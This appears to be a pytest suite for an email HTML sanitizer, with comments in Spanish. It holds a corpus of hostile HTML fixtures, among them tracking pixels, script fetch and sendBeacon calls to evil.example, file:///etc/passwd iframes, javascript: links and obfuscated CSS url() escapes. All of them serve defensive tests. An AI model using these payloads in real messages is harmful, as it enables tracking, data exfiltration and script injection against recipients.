import ast
import base64
import email
import random
import re
import time
from email import policy
from email.message import EmailMessage
from html.parser import HTMLParser

import pytest

from scripts.eml import eml_html_safe
from scripts.eml.eml_html_safe import (
    BLOCK_CODES,
    CidImages,
    SanitizeResult,
    collect_cid_images,
    sanitize_email_html,
)


# -------------------------------------------------
# Fixtures en línea
# -------------------------------------------------
PNG_1X1 = base64.b64decode(
    "iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mP8z8BQDwAEhQGAhKmMIQAAAABJRU5ErkJggg=="
)
JPEG_HEADER = b"\xff\xd8\xff\xe0"
JPEG_BYTES = JPEG_HEADER + b"\x00" * 16


def make_jpeg_bytes(size: int) -> bytes:
    if size < len(JPEG_HEADER):
        size = len(JPEG_HEADER)
    return JPEG_HEADER + b"\x00" * (size - len(JPEG_HEADER))
GIF_BYTES = b"GIF89a" + b"\x00" * 16
WEBP_BYTES = b"RIFF\x1a\x00\x00\x00WEBPVP8 " + b"\x00" * 16
SVG_BYTES = b'<svg xmlns="http://www.w3.org/2000/svg"><script>alert(1)</script></svg>'
PNG_SIG = b"\x89PNG\r\n\x1a\n"


def build_message(html: str, related: list[tuple[bytes, str, str, str]] | None = None):
    """
    Construye un EmailMessage con cuerpo HTML y partes relacionadas.
    related: lista de (datos, maintype, subtype, content_id).
    Se hace una vuelta por bytes para imitar un .eml leído de disco.
    """
    msg = EmailMessage()
    msg["Subject"] = "Prueba"
    msg["From"] = "a@example.com"
    msg["To"] = "b@example.com"
    msg.set_content("texto plano")
    msg.add_alternative(html, subtype="html")

    html_part = msg.get_payload()[1]
    for data, maintype, subtype, cid in related or []:
        html_part.add_related(data, maintype, subtype, cid=cid)

    return email.message_from_bytes(msg.as_bytes(), policy=policy.default)


def cids(related, html="<p>x</p>"):
    return collect_cid_images(build_message(html, related))


HOSTILE_CORPUS = {
    "img_remota": (
        '<p>a</p><img src="http://evil.example/pixel.gif">',
        "recurso_remoto",
    ),
    "srcset": (
        '<img srcset="http://evil.example/a.png 1x, http://evil.example/b.png 2x">',
        "recurso_remoto",
    ),
    "link_stylesheet": (
        '<link rel="stylesheet" href="http://evil.example/x.css"><p>t</p>',
        "recurso_remoto",
    ),
    "link_prefetch_preconnect_icon": (
        '<link rel="prefetch" href="http://evil.example/1">'
        '<link rel="preconnect" href="http://evil.example">'
        '<link rel="icon" href="http://evil.example/i.ico"><p>t</p>',
        "recurso_remoto",
    ),
    "style_import": (
        '<style>@import url("http://evil.example/a.css"); p{color:red}</style><p>t</p>',
        "recurso_remoto",
    ),
    "font_face_url": (
        '<style>@font-face{font-family:X;src:url(http://evil.example/f.woff)}'
        ' p{color:red}</style><p>t</p>',
        "recurso_remoto",
    ),
    "style_inline_background_url": (
        '<div style="background-image:url(http://evil.example/bg.png);color:red">t</div>',
        "recurso_remoto",
    ),
    "atributo_background": (
        '<table background="http://evil.example/bg.png"><tr><td>t</td></tr></table>',
        "recurso_remoto",
    ),
    "script_fetch_sendbeacon": (
        '<p>a</p><script>fetch("http://evil.example/c");'
        'navigator.sendBeacon("http://evil.example/b")</script><p>b</p>',
        "script",
    ),
    "iframe_http": (
        '<p>a</p><iframe src="http://evil.example/f"></iframe><p>b</p>',
        "elemento_activo",
    ),
    "iframe_file": (
        '<p>a</p><iframe src="file:///etc/passwd"></iframe><p>b</p>',
        "elemento_activo",
    ),
    "embed": (
        '<p>a</p><embed src="http://evil.example/e.swf"><p>b</p>',
        "elemento_activo",
    ),
    "object": (
        '<p>a</p><object data="http://evil.example/o.swf"><param name="x" value="y">'
        "</object><p>b</p>",
        "elemento_activo",
    ),
    "video_poster": (
        '<p>a</p><video poster="http://evil.example/p.png" src="http://evil.example/v.mp4">'
        "</video><p>b</p>",
        "elemento_activo",
    ),
    "svg_image_href": (
        '<p>a</p><svg><image href="http://evil.example/s.png"/></svg><p>b</p>',
        "elemento_activo",
    ),
    "meta_refresh": (
        '<meta http-equiv="refresh" content="0;url=http://evil.example/"><p>t</p>',
        "navegacion",
    ),
    "base_href": (
        '<base href="http://evil.example/"><p>t</p>',
        "navegacion",
    ),
    "form_action": (
        '<p>a</p><form action="http://evil.example/post"><input name="q"></form><p>b</p>',
        "navegacion",
    ),
    "evento_onerror": (
        '<img src="x" onerror="alert(1)"><p>t</p>',
        "atributo_evento",
    ),
    "evento_onload": (
        '<div onload="alert(1)">t</div>',
        "atributo_evento",
    ),
    "evento_onclick": (
        '<p onclick="alert(1)">t</p>',
        "atributo_evento",
    ),
    "href_javascript": (
        '<a href="javascript:alert(1)">t</a>',
        "enlace_no_seguro",
    ),
    "href_javascript_mayusculas": (
        '<a href="JaVaScRiPt:alert(1)">t</a>',
        "enlace_no_seguro",
    ),
    "href_javascript_tabulador": (
        '<a href="java\tscript:alert(1)">t</a>',
        "enlace_no_seguro",
    ),
    "mso_condicional": (
        '<p>a</p><!--[if mso]><img src="http://evil.example/mso.gif"><![endif]--><p>b</p>',
        None,
    ),
}

HOSTILE_HTML_FIXTURES = [html for html, _ in HOSTILE_CORPUS.values()]

_EXTRA_HOSTILE_HREF = [
    f'<a href="{href}">t</a>'
    for href in (
        "file:///etc/passwd",
        "data:text/html,<script>alert(1)</script>",
        "vbscript:msgbox(1)",
        "/ruta/relativa",
        "relativo.html",
        "//evil.example/x",
        "  javascript:alert(1)",
        "\x01javascript:alert(1)",
        "",
    )
]

_EXTRA_HOSTILE_STYLE_ATTR = [
    f'<div style="color:red;{style}">t</div>'
    for style in (
        "background:url(http://evil.example/a.png)",
        "background:URL( 'http://evil.example/a.png' )",
        "background:u\\72l(http://evil.example/a.png)",
        "background:ur/* x */l(http://evil.example/a.png)",
        "background:image-set('http://evil.example/a.png' 1x)",
        "width:expression(alert(1))",
        "behavior:url(evil.htc)",
        "-moz-binding:url(http://evil.example/x.xml#a)",
        "background:url(http://evil.example/a.png",
    )
]

_EXTRA_HOSTILE_STYLE_TAG = [
    f"<style>{css} .k{{color:blue}}</style><p>t</p>"
    for css in (
        "@import 'http://evil.example/a.css';",
        "@IMPORT url(http://evil.example/a.css);",
        "@im/* c */port 'http://evil.example/a.css';",
        "@\\69mport 'http://evil.example/a.css';",
        "@font-face { font-family: X; src: url(http://evil.example/f.woff) }",
        "@FONT-FACE{src:URL(http://evil.example/f.woff)}",
    )
]

_EXTRA_HOSTILE_IMG_SRC = [
    f'<img src="{src}">'
    for src in (
        "http://evil.example/a.png",
        "https://evil.example/a.png",
        "//evil.example/a.png",
        "file:///etc/passwd",
        "relativa/a.png",
        "",
    )
]

BENIGN_HTML_FIXTURES = [
    "<p>Canción del año: piñata, café &amp; té &lt;b&gt; a&nbsp;b</p>",
    (
        '<table cellpadding="2" width="100%"><tr>'
        '<td colspan="2" bgcolor="#eeeeee" style="color:#ff0000;font-size:14px">Total</td>'
        "</tr></table>"
    ),
    (
        '<style>.titulo{color:#333;font-weight:bold}.caja{margin:0}</style>'
        '<p class="titulo">Hola</p>'
    ),
    (
        '<a href="https://ok.example/a?x=1&y=2">web</a> '
        '<a href="MAILTO:ana@example.com">correo</a>'
    ),
    "linea 1<br>linea 2<br/>linea 3",
    (
        "<!DOCTYPE html><html><head><title>Asunto</title><meta charset='utf-8'></head>"
        "<body><p>Cuerpo</p></body></html>"
    ),
    (
        "<html><head><style>.a{color:red}</style></head><body><p class='a'>x</p></body></html>"
    ),
    "<o:p>texto <foo bar=1>dentro</foo></o:p>",
    (
        '<?xml version="1.0"?><!DOCTYPE html><!-- nota --><p>t</p>'
        "<!--[if mso]><p>solo outlook</p><![endif]-->"
    ),
    '<p data-x="1" contenteditable="true" class="a">t</p>',
    '<div style="scroll-behavior:smooth">t</div>',
    '<a href="https://ok.example/" target="_blank" ping="https://evil.example/p" download>t</a>',
    '<p title=\'x" onmouseover="alert(1)\'>t</p>',
    '<style>.a:after{content:"</b>"}</style><p>t</p>',
    "<b><i>x</b></i>",
    "<div><p>abc",
    "texto</div></b>fin",
    '<p class="a" class="b">t</p>',
    "<p>t</p>",
    "",
    "<",
    "<<<>>>",
    "<p",
    '<a href="',
    "&",
    "\x00<p>t</p>",
    "<!--",
    "<![CDATA[x]",
]

def _assert_sanitized_output_invariants(html: str) -> None:
    lowered = html.lower()
    for forbidden in (
        "<script", "<iframe", "<meta", "<base", "<link", "file:",
    ):
        assert forbidden not in lowered, forbidden

    class Checker(HTMLParser):
        def __init__(self):
            super().__init__()
            self._style_depth = 0

        def _reject_css_network_refs(self, css: str) -> None:
            low = css.lower()
            if "url(" in low or "@import" in low:
                raise AssertionError("referencia de red en CSS activo")

        def handle_starttag(self, tag, attrs):
            for name, value in attrs:
                lowered_name = (name or "").lower()
                if lowered_name.startswith("on"):
                    raise AssertionError(f"atributo de evento en salida: {name}")
                if lowered_name in ("srcset", "background", "ping", "download"):
                    raise AssertionError(f"atributo prohibido en salida: {name}")
                if lowered_name == "style":
                    self._reject_css_network_refs(value or "")
                if (tag or "").lower() == "img" and lowered_name == "src":
                    src = (value or "").strip().lower()
                    if src and not src.startswith("data:image/"):
                        raise AssertionError("img con origen remoto o no permitido")
                if (tag or "").lower() == "a" and lowered_name == "href":
                    href = (value or "").strip().lower()
                    if href.startswith("javascript:") or href.startswith("file:"):
                        raise AssertionError("href no seguro en salida")

            if (tag or "").lower() == "style":
                self._style_depth += 1

        def handle_startendtag(self, tag, attrs):
            self.handle_starttag(tag, attrs)

        def handle_endtag(self, tag):
            if (tag or "").lower() == "style":
                self._style_depth = max(0, self._style_depth - 1)

        def handle_data(self, data):
            if self._style_depth:
                self._reject_css_network_refs(data)

    Checker().feed(html)
    Checker().close()


def _assert_sanitize_idempotent(html: str, cid_images: CidImages | None = None) -> None:
    first = sanitize_email_html(html, cid_images)
    second = sanitize_email_html(first.html)
    assert second.html == first.html
    assert second.blocked == {}


def _fuzz_fragment_corpus() -> list[str]:
    pool: list[str] = []
    pool.extend(HOSTILE_HTML_FIXTURES)
    pool.extend(_EXTRA_HOSTILE_HREF)
    pool.extend(_EXTRA_HOSTILE_STYLE_ATTR)
    pool.extend(_EXTRA_HOSTILE_STYLE_TAG)
    pool.extend(_EXTRA_HOSTILE_IMG_SRC)
    pool.extend(BENIGN_HTML_FIXTURES)

    fragments: list[str] = []
    for piece in pool:
        fragments.append(piece)
        if len(piece) > 1:
            # Solo el prefijo: el sufijo suele empezar a mitad de etiqueta/CSS.
            fragments.append(piece[: len(piece) // 2])
    return fragments


# -------------------------------------------------
# A. Corpus hostil
# -------------------------------------------------
@pytest.mark.parametrize("name", sorted(HOSTILE_CORPUS))
def test_hostile_vector_is_neutralized(name):
    html, expected_code = HOSTILE_CORPUS[name]
    result = sanitize_email_html(html)

    assert "evil.example" not in result.html
    assert "file:" not in result.html
    if expected_code is not None:
        assert result.blocked.get(expected_code, 0) >= 1, result.blocked


def test_hostile_corpus_global_checks():
    outputs = [
        sanitize_email_html(html).html for html, _ in HOSTILE_CORPUS.values()
    ]
    outputs.append(
        sanitize_email_html('<a href="http://ok.example/">enlace</a>').html
    )
    combined = "\n".join(outputs)

    # Los href de <a> son el único sitio donde puede aparecer http://
    without_hrefs = re.sub(r'href="[^"]*"', "", combined)
    assert "http://" not in without_hrefs
    assert 'href="http://ok.example/"' in combined

    for forbidden in (
        "file:", "url(", "@import", "<script", "<iframe", "<meta", "<base",
        "<link", "srcset", "poster",
    ):
        assert forbidden not in combined, forbidden

    assert not re.search(r"\bon\w+\s*=", combined)


def test_hostile_text_around_vectors_is_kept():
    html, _ = HOSTILE_CORPUS["script_fetch_sendbeacon"]
    result = sanitize_email_html(html)
    assert "<p>a</p>" in result.html
    assert "<p>b</p>" in result.html
    assert "fetch" not in result.html
    assert "sendBeacon" not in result.html


def test_unsafe_link_keeps_text_and_drops_href():
    result = sanitize_email_html('<a href="javascript:alert(1)" target="_blank">clic</a>')
    assert result.html == "<a>clic</a>"
    assert result.blocked == {"enlace_no_seguro": 1}


@pytest.mark.parametrize("href", [
    "file:///etc/passwd",
    "data:text/html,<script>alert(1)</script>",
    "vbscript:msgbox(1)",
    "/ruta/relativa",
    "relativo.html",
    "//evil.example/x",
    "  javascript:alert(1)",
    "\x01javascript:alert(1)",
    "",
])
def test_unsafe_href_schemes_are_removed(href):
    result = sanitize_email_html(f'<a href="{href}">t</a>')
    assert "href" not in result.html
    assert result.blocked == {"enlace_no_seguro": 1}


def test_link_attributes_target_ping_download_are_removed():
    result = sanitize_email_html(
        '<a href="https://ok.example/" target="_blank" ping="https://evil.example/p" download>t</a>'
    )
    assert result.html == '<a href="https://ok.example/">t</a>'


def test_attribute_quote_injection_does_not_create_attributes():
    result = sanitize_email_html('<p title=\'x" onmouseover="alert(1)\'>t</p>')

    seen = []

    class Collector(HTMLParser):
        def handle_starttag(self, tag, attrs):
            seen.append((tag, attrs))

    Collector().feed(result.html)
    assert seen == [("p", [("title", 'x" onmouseover="alert(1)')])]


@pytest.mark.parametrize("style", [
    "background:url(http://evil.example/a.png)",
    "background:URL( 'http://evil.example/a.png' )",
    "background:u\\72l(http://evil.example/a.png)",
    "background:ur/* x */l(http://evil.example/a.png)",
    "background:image-set('http://evil.example/a.png' 1x)",
    "width:expression(alert(1))",
    "behavior:url(evil.htc)",
    "-moz-binding:url(http://evil.example/x.xml#a)",
    "background:url(http://evil.example/a.png",
])
def test_css_vectors_are_removed_from_style_attribute(style):
    result = sanitize_email_html(f'<div style="color:red;{style}">t</div>')
    lowered = result.html.lower()

    assert "evil" not in lowered
    assert "url(" not in lowered
    assert "expression" not in lowered
    assert "behavior" not in lowered
    assert "binding" not in lowered
    assert "color:red" in result.html
    assert result.blocked.get("recurso_remoto", 0) >= 1


@pytest.mark.parametrize("css", [
    "@import 'http://evil.example/a.css';",
    "@IMPORT url(http://evil.example/a.css);",
    "@im/* c */port 'http://evil.example/a.css';",
    "@\\69mport 'http://evil.example/a.css';",
    "@font-face { font-family: X; src: url(http://evil.example/f.woff) }",
    "@FONT-FACE{src:URL(http://evil.example/f.woff)}",
])
def test_css_vectors_are_removed_from_style_element(css):
    result = sanitize_email_html(f"<style>{css} .k{{color:blue}}</style><p>t</p>")
    lowered = result.html.lower()

    assert "evil" not in lowered
    assert "import" not in lowered
    assert "font-face" not in lowered
    assert ".k{color:blue}" in result.html
    assert result.blocked.get("recurso_remoto", 0) >= 1


def test_style_content_escapes_closing_sequences():
    result = sanitize_email_html('<style>.a:after{content:"</b>"}</style><p>t</p>')
    assert "</b>" not in result.html
    assert '<\\/b>' in result.html


def test_scroll_behavior_is_not_confused_with_behavior():
    result = sanitize_email_html('<div style="scroll-behavior:smooth">t</div>')
    assert "scroll-behavior:smooth" in result.html
    assert result.blocked == {}


# -------------------------------------------------
# B. Contenido legítimo
# -------------------------------------------------
def test_text_with_accents_and_entities_is_preserved():
    result = sanitize_email_html(
        "<p>Canción del año: piñata, café &amp; té &lt;b&gt; a&nbsp;b</p>"
    )
    assert "Canción del año: piñata, café &amp; té &lt;b&gt; a\xa0b" in result.html
    assert "<b>" not in result.html
    assert result.blocked == {}


def test_table_with_colspan_and_inline_format_is_preserved():
    html = (
        '<table cellpadding="2" width="100%"><tr>'
        '<td colspan="2" bgcolor="#eeeeee" style="color:#ff0000;font-size:14px">Total</td>'
        "</tr></table>"
    )
    result = sanitize_email_html(html)

    assert 'colspan="2"' in result.html
    assert 'bgcolor="#eeeeee"' in result.html
    assert "color:#ff0000;font-size:14px" in result.html
    assert "<table" in result.html and "</table>" in result.html
    assert result.blocked == {}


def test_style_block_with_class_rules_is_preserved():
    result = sanitize_email_html(
        '<style>.titulo{color:#333;font-weight:bold}.caja{margin:0}</style>'
        '<p class="titulo">Hola</p>'
    )
    assert ".titulo{color:#333;font-weight:bold}.caja{margin:0}" in result.html
    assert '<p class="titulo">Hola</p>' in result.html
    assert result.blocked == {}


def test_https_and_mailto_links_are_preserved():
    result = sanitize_email_html(
        '<a href="https://ok.example/a?x=1&y=2">web</a> '
        '<a href="MAILTO:ana@example.com">correo</a>'
    )
    assert 'href="https://ok.example/a?x=1&amp;y=2"' in result.html
    assert 'href="MAILTO:ana@example.com"' in result.html
    assert result.blocked == {}


def test_line_breaks_are_preserved():
    result = sanitize_email_html("linea 1<br>linea 2<br/>linea 3")
    assert result.html == "linea 1<br>linea 2<br>linea 3"


def test_output_is_a_body_fragment():
    result = sanitize_email_html(
        "<!DOCTYPE html><html><head><title>Asunto</title><meta charset='utf-8'></head>"
        "<body><p>Cuerpo</p></body></html>"
    )
    lowered = result.html.lower()
    for tag in ("<html", "<head", "<body", "<title", "<meta", "doctype"):
        assert tag not in lowered
    assert "Asunto" not in result.html
    assert "<p>Cuerpo</p>" in result.html


def test_style_inside_head_is_preserved():
    result = sanitize_email_html(
        "<html><head><style>.a{color:red}</style></head><body><p class='a'>x</p></body></html>"
    )
    assert "<style>.a{color:red}</style>" in result.html
    assert '<p class="a">x</p>' in result.html


def test_unknown_tags_are_stripped_but_text_is_kept():
    result = sanitize_email_html("<o:p>texto <foo bar=1>dentro</foo></o:p>")
    assert result.html == "texto dentro"


def test_comments_doctype_and_processing_instructions_are_removed():
    result = sanitize_email_html(
        '<?xml version="1.0"?><!DOCTYPE html><!-- nota --><p>t</p>'
        "<!--[if mso]><p>solo outlook</p><![endif]-->"
    )
    assert result.html == "<p>t</p>"


def test_unsupported_attributes_are_dropped():
    result = sanitize_email_html('<p data-x="1" contenteditable="true" class="a">t</p>')
    assert result.html == '<p class="a">t</p>'


# -------------------------------------------------
# C. Imágenes cid:
# -------------------------------------------------
def test_valid_png_cid_becomes_data_uri():
    images = cids([(PNG_1X1, "image", "png", "<logo@example>")])
    result = sanitize_email_html('<p>x</p><img src="cid:logo@example" alt="logo">', images)

    expected = "data:image/png;base64," + base64.b64encode(PNG_1X1).decode()
    assert f'<img src="{expected}" alt="logo">' in result.html
    assert result.cid_resolved == 1
    assert result.blocked == {}


@pytest.mark.parametrize("data,subtype,mime", [
    (PNG_1X1, "png", "image/png"),
    (JPEG_BYTES, "jpeg", "image/jpeg"),
    (GIF_BYTES, "gif", "image/gif"),
    (WEBP_BYTES, "webp", "image/webp"),
])
def test_all_allowed_signatures_are_accepted(data, subtype, mime):
    images = cids([(data, "image", subtype, "<img1>")])
    assert images.images["img1"].mime == mime
    assert images.rejected == {}


def test_mime_comes_from_signature_not_from_declared_type():
    images = cids([(JPEG_BYTES, "image", "png", "<img1>")])
    assert images.images["img1"].mime == "image/jpeg"


def test_cid_with_percent_encoding_and_different_case_is_resolved():
    images = cids([(PNG_1X1, "image", "png", "<Imagen Uno@Example.COM>")])
    result = sanitize_email_html('<img src="CID:imagen%20UNO%40example.com">', images)

    assert result.cid_resolved == 1
    assert 'src="data:image/png;base64,' in result.html


def test_content_id_with_spaces_and_brackets_is_normalized():
    images = cids([(PNG_1X1, "image", "png", "<  A1@x  >")])
    assert "a1@x" in images.images


def test_part_declared_png_but_really_html_is_rejected():
    html_body = b"<html><script>alert(1)</script></html>"
    images = cids([(html_body, "image", "png", "<fake>")])

    assert images.images == {}
    assert images.rejected == {"formato": 1}

    result = sanitize_email_html('<img src="cid:fake">', images)
    assert "<img" not in result.html
    assert "docflow-img-omitida" in result.html
    assert "formato no admitido" in result.html
    assert result.blocked == {}
    assert result.cid_resolved == 0
    assert result.cid_omitted == 1


def test_svg_is_always_rejected():
    images = cids([(SVG_BYTES, "image", "svg+xml", "<vec>")])
    assert images.images == {}
    assert images.rejected == {"formato": 1}


def test_svg_declared_as_png_is_rejected():
    images = cids([(SVG_BYTES, "image", "png", "<vec>")])
    assert images.images == {}
    assert images.rejected == {"formato": 1}


def test_riff_without_webp_marker_is_rejected():
    riff_wav = b"RIFF\x1a\x00\x00\x00WAVEfmt " + b"\x00" * 16
    images = cids([(riff_wav, "image", "webp", "<w>")])
    assert images.images == {}
    assert images.rejected == {"formato": 1}


def test_per_image_limit_is_enforced():
    big = PNG_SIG + b"\x00" * eml_html_safe.MAX_IMAGE_BYTES  # un byte por encima
    images = cids([(big, "image", "png", "<big>")])

    assert images.images == {}
    assert images.rejected == {"tamano": 1}


def test_image_exactly_at_limit_is_accepted(monkeypatch):
    monkeypatch.setattr(eml_html_safe, "MAX_IMAGE_BYTES", len(PNG_SIG) + 100)
    data = PNG_SIG + b"\x00" * 100
    images = cids([(data, "image", "png", "<ok>")])

    assert "ok" in images.images
    assert images.rejected == {}


def test_total_limit_is_enforced(monkeypatch):
    monkeypatch.setattr(eml_html_safe, "MAX_IMAGE_BYTES", 1000)
    monkeypatch.setattr(eml_html_safe, "MAX_TOTAL_IMAGE_BYTES", 2500)
    chunk = PNG_SIG + b"\x00" * 892  # 900 bytes
    images = cids([
        (chunk, "image", "png", "<a>"),
        (chunk, "image", "png", "<b>"),
        (chunk, "image", "png", "<c>"),
    ])

    assert sorted(images.images) == ["a", "b"]
    assert images.rejected == {"total": 1}


def test_limits_have_the_documented_values():
    assert eml_html_safe.MAX_IMAGE_BYTES == 20 * 1024 * 1024
    assert eml_html_safe.MAX_TOTAL_IMAGE_BYTES == 50 * 1024 * 1024


def test_unresolved_cid_is_removed_and_counted():
    result = sanitize_email_html('<p>antes</p><img src="cid:no-existe"><p>despues</p>')

    assert "<img" not in result.html
    assert "no encontrada en el correo" in result.html
    assert result.html.startswith("<p>antes</p><span class=")
    assert result.html.endswith("</span><p>despues</p>")
    assert result.blocked == {"cid_no_resuelto": 1}
    assert result.cid_resolved == 0
    assert result.cid_omitted == 1


def test_cid_without_images_object_is_unresolved():
    result = sanitize_email_html('<img src="cid:a">', None)
    assert result.blocked == {"cid_no_resuelto": 1}
    assert result.cid_omitted == 1
    assert "no encontrada en el correo" in result.html


def test_parts_without_content_id_are_ignored():
    msg = EmailMessage()
    msg.set_content("texto")
    msg.add_attachment(PNG_1X1, maintype="image", subtype="png", filename="a.png")
    images = collect_cid_images(msg)

    assert images.images == {}
    assert images.rejected == {}


def test_collect_cid_images_returns_cidimages():
    assert isinstance(collect_cid_images(EmailMessage()), CidImages)


def test_data_uri_png_is_revalidated_and_kept():
    uri = "data:image/png;base64," + base64.b64encode(PNG_1X1).decode()
    result = sanitize_email_html(f'<img src="{uri}">')
    assert f'<img src="{uri}">' in result.html
    assert result.blocked == {}


@pytest.mark.parametrize("uri", [
    "data:image/png;base64," + base64.b64encode(b"<script>alert(1)</script>").decode(),
    "data:image/png;base64,!!!no-es-base64!!!",
    "data:image/svg+xml;base64," + base64.b64encode(SVG_BYTES).decode(),
    "data:text/html;base64," + base64.b64encode(b"<script>").decode(),
    "data:image/png,%89PNG",
])
def test_invalid_data_uri_images_are_removed(uri):
    result = sanitize_email_html(f'<p>x</p><img src="{uri}">')
    assert result.html == "<p>x</p>"


def test_oversized_data_uri_is_removed(monkeypatch):
    monkeypatch.setattr(eml_html_safe, "MAX_IMAGE_BYTES", 50)
    uri = "data:image/png;base64," + base64.b64encode(PNG_SIG + b"\x00" * 100).decode()
    result = sanitize_email_html(f'<img src="{uri}">')
    assert "<img" not in result.html


@pytest.mark.parametrize("src", [
    "http://evil.example/a.png",
    "https://evil.example/a.png",
    "//evil.example/a.png",
    "file:///etc/passwd",
    "relativa/a.png",
    "",
])
def test_other_image_sources_are_removed_as_remote(src):
    result = sanitize_email_html(f'<img src="{src}">')
    assert "<img" not in result.html
    assert result.blocked == {"recurso_remoto": 1}
    assert result.cid_omitted == 0


def test_cid_jpeg_de_siete_mb_se_muestra_como_data_uri():
    data = make_jpeg_bytes(7 * 1024 * 1024)
    images = cids([(data, "image", "jpeg", "<foto@x>")])
    result = sanitize_email_html('<img src="cid:foto@x" alt="firma">', images)

    assert result.cid_resolved == 1
    assert result.cid_omitted == 0
    assert 'src="data:image/jpeg;base64,' in result.html


def test_cid_jpeg_de_veintiun_mb_muestra_marca_de_omision():
    data = make_jpeg_bytes(21 * 1024 * 1024)
    images = cids([(data, "image", "jpeg", "<foto>")])
    result = sanitize_email_html('<img src="cid:foto" alt="foto.jpg">', images)

    assert "<img" not in result.html
    assert (
        "[Imagen incrustada no mostrada: foto.jpg — demasiado grande]"
        in result.html
    )
    assert result.cid_omitted == 1
    assert images.rejected_cids.get("foto") == "tamano"


def test_cid_svg_rechazado_muestra_formato_no_admitido():
    images = cids([(SVG_BYTES, "image", "svg+xml", "<vec>")])
    result = sanitize_email_html('<img src="cid:vec" alt="vector">', images)

    assert "formato no admitido" in result.html
    assert result.cid_omitted == 1


def test_cid_inexistente_muestra_no_encontrada():
    images = cids([])
    result = sanitize_email_html('<img src="cid:ausente" alt="x">', images)

    assert "no encontrada en el correo" in result.html
    assert result.blocked == {"cid_no_resuelto": 1}
    assert result.cid_omitted == 1


def test_marca_omision_escapa_alt_hostil():
    images = cids([(SVG_BYTES, "image", "png", "<x>")])
    result = sanitize_email_html(
        '<img src="cid:x" alt="<script>x</script>">',
        images,
    )

    assert "<script>" not in result.html
    assert "&lt;script&gt;x&lt;/script&gt;" in result.html
    assert result.cid_omitted == 1


def test_marca_omision_es_idempotente():
    images = cids([(make_jpeg_bytes(21 * 1024 * 1024), "image", "jpeg", "<big>")])
    html = '<img src="cid:big" alt="foto.jpg">'
    first = sanitize_email_html(html, images)
    second = sanitize_email_html(first.html)

    assert second.html == first.html
    assert second.blocked == {}
    assert second.cid_omitted == 0


# -------------------------------------------------
# D. HTML mal formado
# -------------------------------------------------
def test_unclosed_script_does_not_leak_its_text():
    result = sanitize_email_html("<p>antes</p><script>secreto_unico = 1; <p>otro</p>")
    assert "secreto_unico" not in result.html
    assert "otro" not in result.html
    assert "<p>antes</p>" in result.html
    assert result.blocked.get("script") == 1


def test_unclosed_iframe_discards_the_rest():
    result = sanitize_email_html(
        '<p>antes</p><iframe src="http://evil.example/"><p>despues</p><b>mas</b>'
    )
    assert result.html == "<p>antes</p>"
    assert result.blocked == {"elemento_activo": 1}


def test_self_closed_script_is_treated_as_open():
    result = sanitize_email_html('<p>antes</p><script src="x"/><p>resto</p>')
    assert result.html == "<p>antes</p>"


def test_unclosed_title_and_form_discard_the_rest():
    assert sanitize_email_html("<p>a</p><title>x<p>b</p>").html == "<p>a</p>"
    assert sanitize_email_html("<p>a</p><form><p>b</p>").html == "<p>a</p>"


def test_unclosed_style_is_discarded():
    result = sanitize_email_html("<p>a</p><style>.x{color:red} texto_perdido")
    assert "texto_perdido" not in result.html
    assert "<style" not in result.html
    assert "<p>a</p>" in result.html


def test_unclosed_comment_does_not_leak_markup():
    result = sanitize_email_html('<p>a</p><!-- <img src="http://evil.example/x"> <p>b</p>')
    assert "evil" not in result.html
    assert "<img" not in result.html


def test_nested_active_elements_are_dropped_as_a_whole():
    result = sanitize_email_html(
        "<p>a</p><svg><svg><script>x</script></svg><text>dentro</text></svg><p>b</p>"
    )
    assert result.html == "<p>a</p><p>b</p>"


def test_embed_is_void_and_does_not_swallow_the_rest():
    result = sanitize_email_html('<p>a</p><embed src="x"><p>b</p>')
    assert result.html == "<p>a</p><p>b</p>"
    assert result.blocked == {"elemento_activo": 1}


def test_unquoted_attributes_are_handled():
    result = sanitize_email_html(
        "<table><tr><td colspan=2 bgcolor=#ffffff onclick=evil()>"
        "<a href=https://ok.example/x?a=1&b=2 target=_blank>enlace</a>"
        "</td></tr></table>"
    )
    assert 'colspan="2"' in result.html
    assert 'bgcolor="#ffffff"' in result.html
    assert 'href="https://ok.example/x?a=1&amp;b=2"' in result.html
    assert "onclick" not in result.html
    assert "target" not in result.html
    assert result.blocked == {"atributo_evento": 1}


def test_broken_nesting_is_rebalanced():
    assert sanitize_email_html("<b><i>x</b></i>").html == "<b><i>x</i></b>"
    assert sanitize_email_html("<div><p>abc").html == "<div><p>abc</p></div>"
    assert sanitize_email_html("texto</div></b>fin").html == "textofin"


def test_duplicate_attributes_keep_the_first():
    result = sanitize_email_html('<p class="a" class="b">t</p>')
    assert result.html == '<p class="a">t</p>'


def test_garbage_input_does_not_raise():
    for html in ("", "<", "<<<>>>", "<p", '<a href="', "&", "\x00<p>t</p>", "<!--", "<![CDATA[x"):
        result = sanitize_email_html(html)
        assert isinstance(result, SanitizeResult)
        assert "<script" not in result.html


# -------------------------------------------------
# E. Determinismo y códigos
# -------------------------------------------------
def test_same_input_gives_same_output():
    html = "".join(html for html, _ in HOSTILE_CORPUS.values())
    images = cids([(PNG_1X1, "image", "png", "<logo>")])
    html += '<img src="cid:logo">'

    first = sanitize_email_html(html, images)
    second = sanitize_email_html(html, images)

    assert first == second
    assert first.html == second.html
    assert first.blocked == second.blocked


def test_blocked_only_contains_documented_codes():
    html = "".join(html for html, _ in HOSTILE_CORPUS.values())
    html += '<img src="cid:nada">'
    result = sanitize_email_html(html)

    assert set(result.blocked) <= BLOCK_CODES
    assert all(isinstance(count, int) and count > 0 for count in result.blocked.values())


def test_block_codes_are_exactly_the_documented_ones():
    assert BLOCK_CODES == {
        "recurso_remoto", "script", "elemento_activo", "navegacion",
        "atributo_evento", "enlace_no_seguro", "cid_no_resuelto",
    }


def test_blocked_never_stores_urls_or_content():
    result = sanitize_email_html(
        '<img src="http://evil.example/secreto.png"><a href="javascript:evil()">x</a>'
    )
    flat = repr(result.blocked)
    assert "evil" not in flat
    assert "secreto" not in flat


def test_result_is_frozen():
    result = sanitize_email_html("<p>t</p>")
    with pytest.raises(Exception):
        result.html = "otro"


def test_module_is_pure_logic():
    with open(eml_html_safe.__file__, encoding="utf-8") as handle:
        tree = ast.parse(handle.read())

    imported = set()
    for node in ast.walk(tree):
        if isinstance(node, ast.Import):
            imported.update(alias.name.split(".")[0] for alias in node.names)
        elif isinstance(node, ast.ImportFrom):
            imported.add((node.module or "").split(".")[0])

    assert not imported & {"tkinter", "config", "logger", "ui", "utils", "scripts"}
    assert imported <= {
        "base64", "binascii", "email", "html", "re", "urllib", "dataclasses",
    }


# -------------------------------------------------
